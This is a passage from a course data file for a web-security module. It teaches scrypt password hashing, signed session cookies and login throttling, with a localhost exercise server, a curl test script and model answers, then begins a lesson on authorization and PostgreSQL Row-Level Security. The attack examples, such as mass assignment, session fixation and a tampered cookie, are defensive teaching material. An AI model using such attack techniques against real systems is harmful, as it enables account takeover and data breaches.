      "Two topics at a high level. **MFA**: SMS codes are the weakest second factor (SIM swaps, interception), TOTP apps are better but still phishable because a fake site can relay the code in real time, and push approvals suffer from fatigue attacks. **Passkeys** (WebAuthn/FIDO2) use a per-site key pair where the private key never leaves the authenticator and the browser only signs challenges for the origin the passkey was registered to, which makes them phishing-resistant; account recovery then becomes the weak link again. **OAuth 2.0** is delegated authorization with four roles: the resource owner (the user), the client (your app), the authorization server (issues tokens) and the resource server (the API). **OpenID Connect** adds an identity layer on top, an ID token that says who logged in, which is what 'Sign in with Apple' or 'Sign in with Google' uses. Use the authorization code flow with PKCE for SPAs and mobile apps, use a maintained library, and remember that after an OIDC login you still create your own session.",
    ],
    examples: [
      {
        language: 'js',
        title: 'Why not SHA-256: measure the attacker\'s guess rate (bench.mjs)',
        code: `// bench.mjs: why fast hashes are wrong for passwords. Run: node bench.mjs
import { createHash, scryptSync, randomBytes } from 'node:crypto';

let t = performance.now();
for (let i = 0; i < 100_000; i++) createHash('sha256').update('hunter2' + i).digest();
const shaPerSec = 100_000 / ((performance.now() - t) / 1000);

t = performance.now();
for (let i = 0; i < 5; i++) {
  scryptSync('hunter2' + i, randomBytes(16), 64, { N: 2 ** 17, r: 8, p: 1, maxmem: 256 * 1024 * 1024 });
}
const scryptPerSec = 5 / ((performance.now() - t) / 1000);

console.log(\`sha256: ~\${Math.round(shaPerSec).toLocaleString()} guesses/sec on ONE cpu core\`);
console.log(\`scrypt (N=2^17, r=8): ~\${scryptPerSec.toFixed(1)} guesses/sec, and 128 MiB RAM per guess\`);
console.log(\`ratio: ~\${Math.round(shaPerSec / scryptPerSec).toLocaleString()}x slower for the attacker\`);
// Sample output on one laptop core:
//   sha256: ~330,000 guesses/sec on ONE cpu core
//   scrypt (N=2^17, r=8): ~1.8 guesses/sec, and 128 MiB RAM per guess`,
      },
      {
        language: 'js',
        title: 'Password hashing with node:crypto scrypt and constant-time verification',
        code: `import { scrypt, randomBytes, timingSafeEqual } from 'node:crypto';
import { promisify } from 'node:util';

const scryptAsync = promisify(scrypt);

// ---- 1. password hashing ----
const SCRYPT = { N: 2 ** 17, r: 8, p: 1, maxmem: 256 * 1024 * 1024 }; // OWASP minimum for scrypt
const KEYLEN = 64;

async function hashPassword(password) {
  const salt = randomBytes(16);
  const key = await scryptAsync(password.normalize('NFKC'), salt, KEYLEN, SCRYPT);
  // Self-describing format so parameters can be upgraded later.
  return \`scrypt$\${SCRYPT.N}$\${SCRYPT.r}$\${SCRYPT.p}$\${salt.toString('base64')}$\${key.toString('base64')}\`;
}

async function verifyPassword(password, stored) {
  const [alg, N, r, p, saltB64, keyB64] = stored.split('$');
  if (alg !== 'scrypt') return false;
  const expected = Buffer.from(keyB64, 'base64');
  const actual = await scryptAsync(password.normalize('NFKC'), Buffer.from(saltB64, 'base64'), expected.length, {
    N: Number(N), r: Number(r), p: Number(p), maxmem: SCRYPT.maxmem,
  });
  return timingSafeEqual(actual, expected);
}

// A precomputed hash so unknown emails cost the same time as known ones.
const DUMMY_HASH = await hashPassword(randomBytes(16).toString('hex'));`,
      },
      {
        language: 'js',
        title: 'Signed, host-only, HttpOnly session cookie (excerpt; COOKIE_SECRET from config)',
        code: `import { createHmac, timingSafeEqual } from 'node:crypto';
const COOKIE_SECRET = process.env.COOKIE_SECRET;

// ---- 2. signed cookie helpers ----
function sign(value) {
  const mac = createHmac('sha256', COOKIE_SECRET).update(value).digest('base64url');
  return \`\${value}.\${mac}\`;
}
function unsign(signed) {
  const i = signed.lastIndexOf('.');
  if (i < 0) return null;
  const value = signed.slice(0, i);
  const given = Buffer.from(signed.slice(i + 1));
  const expected = Buffer.from(sign(value).slice(i + 1));
  return given.length === expected.length && timingSafeEqual(given, expected) ? value : null;
}
function sessionCookie(id, maxAgeSec) {
  // Add \`Secure\` in production (HTTPS). Omitted here only because localhost is plain HTTP for curl.
  return \`sid=\${encodeURIComponent(sign(id))}; HttpOnly; SameSite=Lax; Path=/; Max-Age=\${maxAgeSec}\`;
}`,
      },
    ],
    keyTakeaways: [
      'Hash passwords with argon2id, scrypt or bcrypt using per-password salts and stored parameters; never a fast hash.',
      'Make unknown and known accounts indistinguishable in timing and messages to prevent enumeration.',
      'Throttle per account and per IP with expiring limits; hard lockouts become a denial-of-service tool.',
      'Session ids: 128+ bits from a CSPRNG, HttpOnly, Secure, SameSite, host-only; rotate on login and expire on the server.',
      'Stateless tokens trade revocation and freshness for fewer lookups; browsers talking to their own backend usually want sessions.',
      'Passkeys are phishing-resistant; OIDC proves identity, then you still issue your own session.',
    ],
    prerequisites: [
      'Core week 43: sessions vs tokens, CSRF and SameSite basics',
      'HTTP cookies and headers (core week 8)',
      'Node.js async/await and the node:http module',
    ],
    prerequisiteWeeks: [8, 38, 43],
    resources: [
      {
        title: 'OWASP Cheat Sheet: Password Storage',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Password_Storage_Cheat_Sheet.html',
        kind: 'docs',
        note: 'Read the sections on hashing vs encryption, salting, work factors and the recommended parameters for argon2id, scrypt, bcrypt and PBKDF2. Note the advice on upgrading legacy hashes.',
        minutes: 10,
      },
      {
        title: 'OWASP Cheat Sheet: Authentication',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Authentication_Cheat_Sheet.html',
        kind: 'docs',
        note: 'Read the parts on authentication error messages and account enumeration, protecting against automated attacks, and account lockout.',
        minutes: 8,
      },
      {
        title: 'OWASP Cheat Sheet: Session Management',
        url: 'https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html',
        kind: 'docs',
        note: 'Read session id properties (length, entropy), cookie attributes, renewing the id after privilege changes, and session expiration (idle and absolute).',
        minutes: 8,
      },
      {
        title: 'Node.js docs: crypto (scrypt, timingSafeEqual, randomBytes)',
        url: 'https://nodejs.org/api/crypto.html',
        kind: 'docs',
        note: 'Look up `crypto.scrypt` (note the `maxmem` option), `crypto.timingSafeEqual` and `crypto.randomBytes`. You will use all three in the exercise.',
        minutes: 4,
      },
      {
        title: 'NIST SP 800-63B: Digital Identity Guidelines, Authentication',
        url: 'https://pages.nist.gov/800-63-3/sp800-63b.html',
        kind: 'docs',
        note: 'Optional: skim the memorized secret verifier requirements (length, breached-password screening, no composition rules or forced rotation). A newer revision may exist; check the current one.',
        minutes: 5,
        verify: true,
      },
      {
        title: 'OAuth 2.0 overview (oauth.net)',
        url: 'https://oauth.net/2/',
        kind: 'article',
        note: 'Optional: read the overview and the PKCE page linked from it to place the four OAuth roles. Do not go deep this week.',
        minutes: 5,
        verify: true,
      },
    ],
    exercise: {
      title: "Build NearBrew's login: scrypt, a signed rotating session and throttling",
      scenario:
        "NearBrew's web dashboard for café owners needs its own login (the mobile app will reuse the same backend later). A teammate wrote the HTTP plumbing with zero dependencies and left the security-critical functions as TODOs. You will implement password hashing, enumeration-resistant login, a signed HttpOnly session cookie with rotation and expiry, and per-IP plus per-account throttling, then prove each property with curl.",
      setup: [
        'Node 20 or newer (`node --version`). No npm packages needed.',
        'mkdir nearbrew-auth && cd nearbrew-auth, save the starter as `auth-server.mjs` and the script as `verify.sh`.',
        'Run `node auth-server.mjs` in one terminal (restart it after each change: all state is in memory). Use a second terminal for curl.',
        'Optional: `npm install argon2` if you want to try argon2id instead of scrypt in step 2.',
      ],
      steps: [
        "Run the starter and try `curl -s -XPOST localhost:3000/signup -H 'content-type: application/json' -d '{\"email\":\"alice@example.com\",\"password\":\"correct horse battery staple\"}'`. It fails because `hashPassword` throws. Read every TODO before writing code.",
        'Implement `hashPassword` and `verifyPassword` with `scryptAsync`, a 16-byte random salt and the SCRYPT parameters, storing `scrypt$N$r$p$salt$key`. Verify with `timingSafeEqual`. Signup then login should return 200; a wrong password should return 401.',
        "Fix the enumeration timing leak: time a failed login for a real and a made-up email with `curl -o /dev/null -w '%{time_total}\\n' ...`. You should see roughly 0.5 s vs a few ms. Create a `DUMMY_HASH` at startup and always run `verifyPassword`. Re-measure until the two are similar.",
        'Implement `sign` and `unsign` (HMAC-SHA256 over the id with COOKIE_SECRET, split on the last dot, constant-time compare) and add `HttpOnly; SameSite=Lax` to `sessionCookie`. Change one character of the cookie and confirm `/me` returns 401.',
        'Session rotation: in `/login`, delete any existing session from the incoming cookie before creating a new one, and reset the account failure counter. Test fixation: log in with a cookie jar, log in again sending that jar, then call `/me` with the old cookie (must be 401) and the new one (200).',
        'Expiry: enforce SESSION_TTL_MS (idle) and SESSION_ABSOLUTE_MS in `getSession`. Temporarily set the idle timeout to 10 seconds, wait 11, and confirm `/me` returns 401. Restore it.',
        'Throttling: implement `tooMany` and `recordFailure` as fixed-window counters. Six wrong passwords for alice should end in 429 with a `Retry-After` header. Twenty-one failures for different emails from your machine should trip the per-IP limit.',
        "Lockout trade-off: while alice is throttled, log in with her correct password. You get 429: an attacker just locked her out. Write three sentences on what you would change for production (for example, exponential backoff instead of a flat window, a step-up challenge, or exempting a device that has logged in successfully before), and implement one.",
        'Run `bash verify.sh` against a freshly started server and check every line matches its expectation. Then write down what logout would require if sessions were stateless JWTs instead.',
      ],
      starter: [
        {
          language: 'js',
          title: 'auth-server.mjs (starter: plumbing done, security TODOs left)',
          code: `// auth-server.mjs (starter): NearBrew auth service, zero dependencies (Node 20+). Run: node auth-server.mjs
import http from 'node:http';
import { scrypt, randomBytes, timingSafeEqual, createHmac } from 'node:crypto';
import { promisify } from 'node:util';

const scryptAsync = promisify(scrypt);
const PORT = 3000;
// In production this comes from a secret manager, never from source code.
const COOKIE_SECRET = process.env.COOKIE_SECRET ?? randomBytes(32).toString('hex');
const SESSION_TTL_MS = 30 * 60 * 1000;        // idle timeout
const SESSION_ABSOLUTE_MS = 8 * 60 * 60 * 1000; // absolute lifetime

// ---- in-memory stores (a real app would use Postgres/Redis) ----
const users = new Map();    // email -> { id, email, passwordHash }
const sessions = new Map(); // sessionId -> { userId, createdAt, lastSeen }

// ---- 1. password hashing (TODO step 2) ----
const SCRYPT = { N: 2 ** 17, r: 8, p: 1, maxmem: 256 * 1024 * 1024 }; // OWASP minimum for scrypt
const KEYLEN = 64;

async function hashPassword(password) {
  // TODO: random 16-byte salt, scryptAsync(password, salt, KEYLEN, SCRYPT),
  // return a self-describing string: scrypt$N$r$p$saltB64$keyB64
  throw new Error('TODO hashPassword');
}

async function verifyPassword(password, stored) {
  // TODO: parse stored, re-derive with the SAME salt and params, compare with timingSafeEqual
  throw new Error('TODO verifyPassword');
}

// TODO step 3: const DUMMY_HASH = await hashPassword(...) so unknown emails cost the same time

// ---- 2. signed cookie helpers (TODO step 4) ----
function sign(value) {
  // TODO: return \`\${value}.\${HMAC-SHA256(COOKIE_SECRET, value) as base64url}\`
  return value;
}
function unsign(signed) {
  // TODO: split on the LAST '.', recompute the MAC, timingSafeEqual, return value or null
  return signed;
}
function parseCookies(header = '') {
  return Object.fromEntries(
    header.split(';').map((c) => c.trim().split('=')).filter(([k, v]) => k && v).map(([k, v]) => [k, decodeURIComponent(v)]),
  );
}
function sessionCookie(id, maxAgeSec) {
  // TODO step 4: add HttpOnly; SameSite=Lax (and Secure in production)
  return \`sid=\${encodeURIComponent(sign(id))}; Path=/; Max-Age=\${maxAgeSec}\`;
}

// ---- 3. sessions ----
function createSession(userId) {
  const id = randomBytes(32).toString('base64url'); // 256 bits from a CSPRNG
  sessions.set(id, { userId, createdAt: Date.now(), lastSeen: Date.now() });
  return id;
}
function getSession(req) {
  const raw = parseCookies(req.headers.cookie).sid;
  const id = raw && unsign(raw);
  const s = id && sessions.get(id);
  if (!s) return null;
  // TODO step 6: enforce SESSION_TTL_MS (idle) and SESSION_ABSOLUTE_MS; delete expired sessions
  s.lastSeen = Date.now();
  return { id, ...s };
}

// ---- 4. login throttling (TODO step 7) ----
const WINDOW_MS = 15 * 60 * 1000;
const LIMITS = { ip: 20, account: 5 };
const failures = new Map(); // key -> { count, resetAt }

/** Returns seconds until the window resets if key is over limit, else null. */
function tooMany(key, limit) {
  return null; // TODO
}
function recordFailure(key) {
  // TODO: start a new window or increment the current one
}

// ---- HTTP plumbing ----
async function readJson(req) {
  let body = '';
  for await (const chunk of req) {
    body += chunk;
    if (body.length > 10_000) throw new Error('too large');
  }
  return JSON.parse(body || '{}');
}
function send(res, status, data, headers = {}) {
  res.writeHead(status, { 'content-type': 'application/json', ...headers });
  res.end(JSON.stringify(data));
}

const server = http.createServer(async (req, res) => {
  try {
    const url = new URL(req.url, \`http://\${req.headers.host}\`);

    if (req.method === 'POST' && url.pathname === '/signup') {
      const { email, password } = await readJson(req);
      if (typeof email !== 'string' || typeof password !== 'string') return send(res, 400, { error: 'email and password required' });
      if (password.length < 12 || password.length > 128) return send(res, 400, { error: 'password must be 12-128 characters' });
      const key = email.trim().toLowerCase();
      // Same response whether or not the account exists, to avoid account enumeration.
      if (!users.has(key)) users.set(key, { id: users.size + 1, email: key, passwordHash: await hashPassword(password) });
      return send(res, 202, { ok: true, message: 'If this email is new, the account was created.' });
    }

    if (req.method === 'POST' && url.pathname === '/login') {
      const { email = '', password = '' } = await readJson(req);
      const key = String(email).trim().toLowerCase();
      const ip = req.socket.remoteAddress; // behind a proxy, use a trusted X-Forwarded-For hop instead
      const retry = tooMany(\`ip:\${ip}\`, LIMITS.ip) ?? tooMany(\`acct:\${key}\`, LIMITS.account);
      if (retry) return send(res, 429, { error: 'too many attempts' }, { 'retry-after': String(retry) });

      const user = users.get(key);
      const ok = user ? await verifyPassword(String(password), user.passwordHash) : false; // TODO step 3: timing leak
      if (!user || !ok) {
        recordFailure(\`ip:\${ip}\`);
        recordFailure(\`acct:\${key}\`);
        return send(res, 401, { error: 'invalid email or password' });
      }
      // TODO step 5: session rotation (delete any pre-login session) and reset the account counter
      const sid = createSession(user.id);
      return send(res, 200, { ok: true }, { 'set-cookie': sessionCookie(sid, SESSION_ABSOLUTE_MS / 1000) });
    }

    if (req.method === 'GET' && url.pathname === '/me') {
      const s = getSession(req);
      if (!s) return send(res, 401, { error: 'not logged in' });
      const user = [...users.values()].find((u) => u.id === s.userId);
      return send(res, 200, { id: user.id, email: user.email, sessionAgeSec: Math.round((Date.now() - s.createdAt) / 1000) });
    }

    if (req.method === 'POST' && url.pathname === '/logout') {
      const s = getSession(req);
      if (s) sessions.delete(s.id); // server-side revocation: the cookie is now worthless
      return send(res, 200, { ok: true }, { 'set-cookie': sessionCookie('', 0) });
    }

    send(res, 404, { error: 'not found' });
  } catch (err) {
    console.error(err.message);
    send(res, 400, { error: 'bad request' });
  }
});

server.listen(PORT, () => console.log(\`auth server on http://localhost:\${PORT}\`));`,
        },
        {
          language: 'bash',
          title: 'verify.sh (run against a freshly started server)',
          code: `#!/usr/bin/env bash
# verify.sh: run against a FRESH server (node auth-server.mjs). Usage: bash verify.sh
B=http://localhost:3000; J='content-type: application/json'; rm -f jar1.txt jar2.txt
PW='correct horse battery staple'

echo '1. signup';  curl -s -XPOST $B/signup -H "$J" -d "{\\"email\\":\\"alice@example.com\\",\\"password\\":\\"$PW\\"}"; echo
echo '2. login sets an HttpOnly, SameSite cookie'
curl -s -i -c jar1.txt -XPOST $B/login -H "$J" -d "{\\"email\\":\\"alice@example.com\\",\\"password\\":\\"$PW\\"}" | grep -i set-cookie
echo '3. /me with cookie (expect 200)'; curl -s -b jar1.txt $B/me; echo
echo '4. tampered cookie (expect 401)'
SID=$(awk '$6=="sid"{print $7}' jar1.txt); [ "\${SID: -1}" = A ] && X=B || X=A
curl -s -b "sid=\${SID%?}$X" $B/me; echo
echo '5. rotation: log in again carrying the old cookie, old one must die'
curl -s -b jar1.txt -c jar2.txt -XPOST $B/login -H "$J" -d "{\\"email\\":\\"alice@example.com\\",\\"password\\":\\"$PW\\"}" >/dev/null
echo -n '   old: '; curl -s -b jar1.txt $B/me; echo
echo -n '   new: '; curl -s -b jar2.txt $B/me; echo
echo '6. timing: known vs unknown email (should be similar)'
for e in alice@example.com nobody@example.com; do
  curl -s -o /dev/null -w "   $e %{time_total}s\\n" -XPOST $B/login -H "$J" -d "{\\"email\\":\\"$e\\",\\"password\\":\\"wrong\\"}"
done
echo '7. account throttle (step 6 already used 1 failure): expect 401 401 401 401 429, then 429 even with the right password'
for i in 1 2 3 4 5; do curl -s -o /dev/null -w '%{http_code} ' -XPOST $B/login -H "$J" -d '{"email":"alice@example.com","password":"wrong"}'; done; echo
curl -s -i -XPOST $B/login -H "$J" -d "{\\"email\\":\\"alice@example.com\\",\\"password\\":\\"$PW\\"}" | grep -iE '^HTTP|retry-after'
echo '8. logout revokes server-side (expect 401 afterwards)'
curl -s -b jar2.txt -XPOST $B/logout >/dev/null; curl -s -b jar2.txt $B/me; echo`,
        },
      ],
      expected: [
        'Signup returns 202 with the same message whether or not the email exists; stored hashes look like `scrypt$131072$8$1$...` and differ for identical passwords.',
        'Failed logins for known and unknown emails take a similar time (both around the scrypt cost, roughly half a second on a laptop).',
        'The Set-Cookie header contains HttpOnly and SameSite=Lax; a tampered cookie gets 401.',
        'After a second login, the pre-login cookie is dead and only the new one works.',
        'The sixth consecutive failure for one account returns 429 with Retry-After; the per-IP limit trips after 20 failures across accounts.',
        'After logout the old cookie returns 401 immediately, because the session was deleted on the server.',
      ],
      hints: [
        "`crypto.scrypt` with N=2^17 and r=8 needs about 128 MiB, above the default `maxmem` of 32 MiB, which is why the starter sets `maxmem: 256 * 1024 * 1024`. Without it you get 'memory limit exceeded'.",
        '`timingSafeEqual` throws if the two buffers have different lengths, so check lengths first in `unsign` (a length mismatch is already a failed verification).',
        'In `unsign`, `sign(value)` returns `value.mac`, so `sign(value).slice(i + 1)` is the expected MAC when `i` is the index of the last dot.',
        'If the server process restarts, all users and sessions disappear by design; run signup again before testing login.',
      ],
      verification: [
        'verify.sh shows: 200 for /me with the cookie, 401 for tampered, 401 for the old cookie after re-login, similar timings in step 6, 429 with Retry-After in step 7, and 401 after logout.',
        'You can explain in one sentence each why the code uses a salt, a memory-hard KDF, a dummy hash, timingSafeEqual, HttpOnly, SameSite, rotation and server-side expiry.',
        'Your lockout write-up names one attack the flat per-account window enables and how your change reduces it.',
      ],
    },
    successChecklist: [
      'Passwords are hashed with scrypt (or argon2id) with a per-user salt and parameters stored with the hash.',
      'Unknown-email logins take about as long as known-email logins and return the same message.',
      'Session cookie is signed, HttpOnly, SameSite=Lax and host-only; tampering is rejected.',
      'Session id rotates on login and expires on the server (idle and absolute).',
      'Per-account and per-IP throttles return 429 with Retry-After.',
      'You wrote down and partly implemented a lockout policy that does not hand attackers a denial-of-service.',
    ],
    questions: [
      {
        question: 'Your users table leaks. Explain what an attacker can do if passwords were stored as salted SHA-256 versus scrypt with N=2^17, and why the salt alone is not enough.',
        answer:
          "With salted SHA-256 the attacker cannot use precomputed rainbow tables and must attack each user separately, but each guess is a single fast hash, so a GPU can test billions of candidates per second and will recover most weak and reused passwords from a dictionary quickly. The salt only forces per-user work; it does not make each guess expensive. With scrypt at N=2^17, r=8, each guess costs on the order of 128 MiB of memory and a noticeable fraction of a second of CPU, so the guess rate drops by many orders of magnitude and GPUs lose much of their advantage because memory bandwidth, not arithmetic, is the bottleneck. Strong passwords become impractical to crack and weak ones take far longer, which buys time to force resets. Storing the parameters with the hash also lets you raise the cost later.",
      },
      {
        question: 'Why should the session id change at login, and what attack does that prevent? What other events should invalidate or rotate sessions?',
        answer:
          "If the id stays the same across login, an attacker who can plant a session id in the victim's browser before they log in (session fixation, for example via a sibling subdomain setting a cookie or a URL that accepts an id) will share the victim's authenticated session the moment the victim logs in, because the attacker already knows that id. Issuing a fresh id at login, and discarding the old server-side record, makes any pre-login id worthless. The same reasoning applies to any privilege change, such as entering an admin mode or completing MFA. Sessions should be invalidated on logout, on password change or reset (ideally offering 'log out other devices'), when an account is disabled, and when they hit their idle or absolute timeout enforced on the server.",
      },
      {
        question: 'A teammate proposes locking an account permanently after five failed logins to stop credential stuffing. What is wrong with this, and what would you propose instead?',
        answer:
          "Permanent lockout lets anyone deny service to any user whose email they know, which is especially damaging for visible accounts like café owners, and it creates a support burden. It also does little against credential stuffing, which tries one or two passwords per account across millions of accounts and spreads attempts over many IPs, so per-account counts rarely reach five. Better: temporary, escalating per-account backoff that resets on success; generous per-IP limits that catch concentrated attacks without punishing shared NATs; a step-up challenge rather than a block after a threshold; screening passwords against breached lists; MFA or passkeys for valuable accounts; and monitoring the global failure rate to detect distributed attacks. Return 429 with Retry-After so legitimate clients behave well.",
      },
    ],
    explainPrompt:
      'Explain to an interviewer how you would design login and sessions for a web dashboard from scratch: how passwords are stored, how the login endpoint resists credential stuffing and enumeration, what the session cookie looks like and why, and when you would choose tokens instead.',
    rubric: [
      'Names a memory-hard KDF with salt and stored parameters, and explains why fast hashes fail.',
      'Addresses enumeration (timing and messages) and credential stuffing with layered, expiring throttles.',
      'Lists cookie attributes and explains what each one prevents, plus rotation and server-side expiry.',
      'Gives a balanced sessions vs stateless tokens comparison centred on revocation, freshness and storage.',
      'Mentions MFA or passkeys and places OIDC correctly as identity, followed by issuing your own session.',
    ],
    referenceExplanation:
      "I'd treat auth as a chain and harden each link. Passwords are stored with a memory-hard KDF, argon2id or scrypt at the current OWASP parameters, with a random salt per user and the parameters stored in the hash string so I can raise the cost and rehash on next login. Fast hashes like SHA-256 are out because a leaked table could be guessed at billions per second. The login endpoint always runs the KDF, against a dummy hash if the email doesn't exist, and returns the same error either way, so attackers can't enumerate accounts by timing or message. For credential stuffing I'd layer defences: per-account and per-IP failure counters in Redis with expiry, escalating backoff instead of permanent lockout, a step-up challenge past a threshold, breached-password screening at signup, and alerts on unusual failure rates. On success I issue a new random 256-bit session id, deleting any previous one to prevent fixation, and store the session server side with created and last-seen times so I can enforce idle and absolute timeouts. The cookie is HttpOnly so XSS can't read it, Secure, SameSite=Lax to cut most CSRF, host-only with the __Host- prefix, and optionally HMAC-signed. Logout and password change delete sessions server side, which is instant revocation. I'd reach for stateless tokens when there's no browser cookie jar or when many services validate requests, for example the mobile app, using short-lived access tokens and rotating refresh tokens in secure storage, accepting that revocation needs extra state. For stronger security I'd add passkeys, which are phishing-resistant, and if we support Sign in with Apple, that's OIDC proving identity, after which we still create our own session.",
    stretch: {
      title: 'Add rehash-on-login and a breached-password check',
      description:
        "Store a few users with weaker parameters (N=2^14), then make login detect outdated parameters and transparently rehash with the current ones. Separately, add a signup check against a local file of the 10,000 most common passwords (and read how the Have I Been Pwned range API's k-anonymity model would let you check breached passwords without sending them).",
    },
    lightTask:
      'In 30 minutes: implement `hashPassword` and `verifyPassword` with node:crypto scrypt and the dummy-hash fix in the starter, then prove with curl that signup and login work and that known and unknown emails take similar time to fail.',
    intensiveExtras: [
      'Move the session store and throttle counters into Redis (Docker `redis:7`) with INCR and EXPIRE, and run two server instances behind different ports to show limits are shared.',
      'Add CSRF protection to the logout and any state-changing route using a per-session synchronizer token, and test it from a page on another port.',
      'Implement a mobile-style token flow: a 5-minute access token (HMAC-signed JSON) plus an opaque refresh token that rotates on every use, with reuse detection that revokes the whole token family.',
      'Swap scrypt for argon2id using the argon2 npm package and compare hash time and memory at OWASP parameters.',
    ],
    minutes: { learn: 30, practice: 60, explain: 30 },
    competencies: ['security', 'backend-services', 'api-design'],
    depth: 'detailed',
  },
  // ---------------------------------------------------------------------------
  // Security module, lesson 3
  // ---------------------------------------------------------------------------
  {
    week: 3,
    module: 'security',
    slug: 'security-authorization-multitenant-rls',
    title: 'Authorization and multi-tenant isolation',
    track: 'security',
    secondaryTracks: ['backend'],
    topics: [
      'authorization models',
      'RBAC / ABAC / ReBAC',
      'deny by default',
      'centralised policy enforcement',
      'BOLA / IDOR',
      'mass assignment',
      'tenant isolation strategies',
      'PostgreSQL Row-Level Security',
    ],
    objective:
      'By the end you can choose an authorization model, enforce it in one deny-by-default place, recognise BOLA and mass-assignment bugs in an API, and use PostgreSQL Row-Level Security with a non-owner role and transaction-scoped tenant context as a backstop that you have proven works.',
    whyItMatters:
      "Broken access control tops both the OWASP Top 10 and the OWASP API Security Top 10, and in multi-tenant SaaS a single forgotten `WHERE tenant_id = ?` is a reportable data breach across customers. Week 43 fixed individual IDORs by scoping queries. At scale you need structure: one policy layer that every endpoint goes through, isolation that also covers caches, jobs and files, and a database that refuses to return another tenant's rows even when application code is wrong.",
    explanation: [
      "An authorization decision is a function: **may this subject perform this action on this resource, in this context?** Authentication (lesson 2) tells you the subject; everything else is authorization. Core week 43 showed the most common bug, an endpoint that checks you are logged in but not that the object is yours. This lesson is about making correct authorization the default outcome of your architecture rather than something each handler remembers.",
      "Pick the simplest **model** that expresses your rules. **RBAC** (role-based) maps roles to permissions: owner, admin, accountant, viewer. In multi-tenant SaaS, role assignments must be **per tenant**: Alice can be an accountant at Acme and a viewer at Globex, so `user.role` as a single column is already a bug. **ABAC** (attribute-based) decides on attributes of the subject, resource and context: an accountant may edit an invoice only while `status != 'paid'`; a café owner may edit opening hours only for cafés where `cafe.owner_id = user.id`. **ReBAC** (relationship-based, the model behind Google's Zanzibar paper and open-source systems like OpenFGA and SpiceDB) derives access from a graph: Bob can view a document because he is a member of a team that is an editor of the folder containing it. Most product apps are RBAC plus a few ownership and attribute rules; reach for ReBAC when sharing and nesting dominate (documents, folders, organisations of organisations), and treat 'role explosion' (`invoice_editor_except_paid_eu_region`) as the signal that you need attributes.",
      "**Deny by default, enforce in one place.** Put every rule in a policy module with a single entry point, for example `authorize(user, 'invoice:update', invoice)`, and make unknown actions and missing memberships return 'deny'. Wire it so that forgetting is safe: a router that requires every route to declare its policy (or an explicit `public: true`) fails closed when a new endpoint is added in a hurry. Hiding a button in React is user experience, not authorization; the server must decide. Return **404** when the resource belongs to a tenant the user cannot see, so you do not confirm it exists, and 403 when they can see it but may not perform the action. Test the policy as a matrix: every role against every action, including the 'no membership' row, because that table is what a reviewer wants to see.",
      "The **OWASP API Security Top 10 (2023)** names the API-shaped versions of these bugs. **API1 Broken Object Level Authorization (BOLA)** is IDOR at API scale: on a booking platform, `GET /bookings/8812` returns any customer's booking, including name and phone number. **API3 Broken Object Property Level Authorization** covers both excessive data exposure (the response includes `internal_notes` or another user's email) and **mass assignment**: `PATCH /bookings/8812` with `{\"price_cents\": 0, \"status\": \"confirmed\"}` is accepted because the handler spreads the request body into an UPDATE. **API5 Broken Function Level Authorization** is a non-admin calling `POST /admin/refunds` because only the admin UI hides it. Defences: object-level checks in the policy layer, an explicit allowlist of writable fields per role, response serializers that pick fields rather than dumping rows, and nested resource checks (for `/tenants/2/invoices/7`, verify the user belongs to tenant 2 **and** invoice 7 belongs to tenant 2).",
      "**Tenant isolation strategies** trade cost for blast radius. **Database per tenant** gives the strongest isolation and easy per-customer restore, at the price of N migrations, connection pools per tenant and higher cost. **Schema per tenant** is a middle ground, but thousands of schemas strain the catalog and a wrong `search_path` silently queries another tenant. **Shared tables with a `tenant_id` column** are the cheapest and most common, and every query depends on being correct. Many SaaS companies run a hybrid: shared tables for most tenants, dedicated databases for the largest or most regulated (this links to core week 40, where tenant id is often the shard key). Isolation is not only SQL: cache keys must include the tenant id (core week 4), background jobs must carry and re-establish tenant context, object storage paths for invoice PDFs and photos need tenant prefixes and scoped signed URLs, search indexes need tenant filters, and logs and analytics exports must not mix customers.",
      "PostgreSQL **Row-Level Security (RLS)** lets the database enforce the tenant filter. After `ALTER TABLE invoices ENABLE ROW LEVEL SECURITY`, roles subject to RLS see no rows at all until a policy allows them: deny by default. A policy's `USING` expression filters which existing rows are visible to SELECT, UPDATE and DELETE; its `WITH CHECK` expression validates new or modified rows for INSERT and UPDATE, so a tenant cannot insert into, or move a row to, another tenant. The tenant context is usually a custom setting: the application runs `SET LOCAL app.tenant_id = '1'` (or `SELECT set_config('app.tenant_id', $1, true)`, which accepts a bind parameter whereas `SET` does not) inside each transaction, and the policy compares `tenant_id = current_setting('app.tenant_id', true)::int`. The second argument `true` makes a missing setting return NULL instead of an error, and since `tenant_id = NULL` is never true, a request that forgot to set the tenant sees nothing, which fails closed.",
      "RLS has sharp edges you must know. **Superusers and roles with `BYPASSRLS` always bypass it**, and the default `postgres` user in the Docker image is a superuser, so testing as that user makes RLS look broken. **Table owners bypass RLS unless you also run `ALTER TABLE ... FORCE ROW LEVEL SECURITY`**, so the application should connect as a separate role that owns nothing; migrations run as the owner. A **session-level `SET`** survives on a pooled connection and leaks into the next request that borrows it, so use `SET LOCAL` or `set_config(..., true)` inside a transaction (critical with node-postgres pools and PgBouncer in transaction mode). After `RESET`, a custom setting can read back as an empty string rather than NULL, so `''::int` raises an error unless you wrap it in `NULLIF(..., '')`. **Views** run with the view owner's privileges by default (use `security_invoker = true` on PostgreSQL 15+), and `SECURITY DEFINER` functions also run as their owner. Finally, unique constraints and foreign keys are checked against all rows, so a global `UNIQUE (invoice_number)` lets one tenant probe for another tenant's numbers through constraint errors: make uniques include `tenant_id`.",
      "Treat RLS as a **backstop, not the primary design**. Keep explicit `WHERE tenant_id = $1` in application queries, because it documents intent, helps the planner use the `(tenant_id, ...)` index and keeps behaviour obvious in code review. RLS then catches the query someone forgets, the quick report written at midnight, and the ORM call that bypasses your repository layer. Add an integration test that seeds two tenants, runs as the application role, and asserts that every repository method returns nothing from the other tenant. Policy predicates add to query cost, so index `tenant_id` first in composite indexes and check plans with EXPLAIN (core week 1).",
      "Finally, **where the tenant id comes from** matters as much as how it is enforced. It must be derived from the authenticated session (the user's verified memberships), never trusted from a header, path segment or request body without checking it against those memberships. For a user in several tenants, the requested tenant is an input to validate, not a fact. The same pattern applies to NearBrew's café-owner dashboard: an owner who manages two cafés is effectively a member of two tenants, and every opening-hours or reply-to-review endpoint needs the same scoping.",
    ],
    examples: [
      {
        language: 'js',
        title: 'One deny-by-default policy module plus a writable-field allowlist (authz.mjs)',
        code: `// authz.mjs: one policy module, deny by default, called by every handler.
const POLICIES = {
